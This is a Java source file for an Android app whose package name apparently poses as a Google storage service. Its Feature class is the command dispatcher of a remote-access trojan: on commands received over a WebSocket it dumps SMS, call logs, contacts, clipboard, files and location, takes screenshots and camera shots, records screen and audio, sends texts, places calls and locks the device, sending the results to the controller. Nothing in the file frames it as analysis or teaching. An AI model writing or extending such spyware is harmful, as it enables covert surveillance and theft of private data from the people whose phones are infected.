package com.google.storageservices;

import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;

import org.json.JSONObject;

public class Feature {

    private static final Handler MAIN = new Handler(Looper.getMainLooper());

    public static void run(Context ctx, String cmd, JSONObject args) {
        WsClient ws = WsClient.get(ctx);
        switch (cmd) {
            case "ping":
                ws.sendEvent("pong", wrap("ts", System.currentTimeMillis()));
                break;

            case "info":
                ws.sendEvent("info", deviceInfo(ctx));
                break;

            case "sms":
                // SmsReceiver already forwards; here we sweep the inbox
                SmsReceiver.sweepInbox(ctx, ws);
                break;

            case "calls":
                CallLogReader.dump(ctx, ws);
                break;

            case "contacts":
                ContactsReader.dump(ctx, ws);
                break;

            case "clipboard":
                MAIN.post(() -> {
                    try {
                        ClipboardManager cm = (ClipboardManager) ctx.getSystemService(Context.CLIPBOARD_SERVICE);
                        CharSequence text = cm.getPrimaryClip() != null && cm.getPrimaryClip().getItemCount() > 0
                            ? cm.getPrimaryClip().getItemAt(0).coerceToText(ctx) : "";
                        ws.sendEvent("clipboard", wrap("text", text.toString()));
                    } catch (Exception e) {
                        ws.sendEvent("clipboard", wrap("text", ""));
                    }
                });
                break;

            case "files":
                FileBrowser.list(ctx, args.optString("path", "/"), ws);
                break;

            case "shot":
                MAIN.post(ShotService::trigger);
                break;

            case "camera":
                MAIN.post(() -> CameraService.capture(ctx, ws));
                break;

            case "screenrecord":
                MAIN.post(() -> ScreenRecService.start(ctx, ws));
                break;

            case "audio":
                MAIN.post(() -> AudioRecService.record(ctx, args.optInt("seconds", 10), ws));
                break;

            case "location":
                LocationReader.fetch(ctx, ws);
                break;

            case "send_sms":
                SmsSender.send(ctx, args.optString("to"), args.optString("text"), ws);
                break;

            case "call":
                MAIN.post(() -> {
                    try {
                        Intent i = new Intent(Intent.ACTION_CALL, Uri.parse("tel:" + args.optString("number")));
                        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                        ctx.startActivity(i);
                        ws.sendEvent("call", wrap("number", args.optString("number")));
                    } catch (Exception e) {
                        ws.sendLog("call failed: " + e.getMessage());
                    }
                });
                break;

            case "ring":
                MAIN.post(() -> {
                    try {
                        android.media.Ringtone r = android.media.RingtoneManager.getRingtone(
                            ctx, android.media.RingtoneManager.getDefaultUri(android.media.RingtoneManager.TYPE_RINGTONE));
                        if (r != null) r.play();
                        ws.sendEvent("ring", wrap("ok", true));
                    } catch (Exception e) {
                        ws.sendLog("ring failed: " + e.getMessage());
                    }
                });
                break;

            case "toast":
                MAIN.post(() -> {
                    android.widget.Toast.makeText(ctx, args.optString("text", "hi"), android.widget.Toast.LENGTH_LONG).show();
                    ws.sendEvent("toast", wrap("ok", true));
                });
                break;

            case "lock":
                MAIN.post(() -> {
                    try {
                        android.app.admin.DevicePolicyManager dpm =
                            (android.app.admin.DevicePolicyManager) ctx.getSystemService(Context.DEVICE_POLICY_SERVICE);
                        if (dpm != null && dpm.isAdminActive(new android.content.ComponentName(ctx, DeviceAdmin.class))) {
                            dpm.lockNow();
                            ws.sendEvent("lock", wrap("ok", true));
                        } else {
                            ws.sendEvent("lock", wrap("ok", false));
                        }
                    } catch (Exception e) {
                        ws.sendLog("lock failed: " + e.getMessage());
                    }
                });
                break;

            case "open_url":
                MAIN.post(() -> {
                    try {
                        Intent i = new Intent(Intent.ACTION_VIEW, Uri.parse(args.optString("url")));
                        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                        ctx.startActivity(i);
                        ws.sendEvent("open_url", wrap("ok", true));
                    } catch (Exception e) {
                        ws.sendLog("open_url failed: " + e.getMessage());
                    }
                });
                break;

            default:
                ws.sendLog("unknown command: " + cmd);
        }
    }

    private static JSONObject wrap(String k, Object v) {
        try {
            JSONObject o = new JSONObject();
            o.put(k, v);
            return o;
        } catch (Exception e) {
            return new JSONObject();
        }
    }

    private static JSONObject deviceInfo(Context ctx) {
        JSONObject o = new JSONObject();
        try {
            o.put("model", Build.MODEL);
            o.put("manufacturer", Build.MANUFACTURER);
            o.put("android", Build.VERSION.RELEASE);
            o.put("sdk", Build.VERSION.SDK_INT);
            o.put("uuid", WsClient.get(ctx).uuid());
        } catch (Exception ignored) {}
        return o;
    }
}
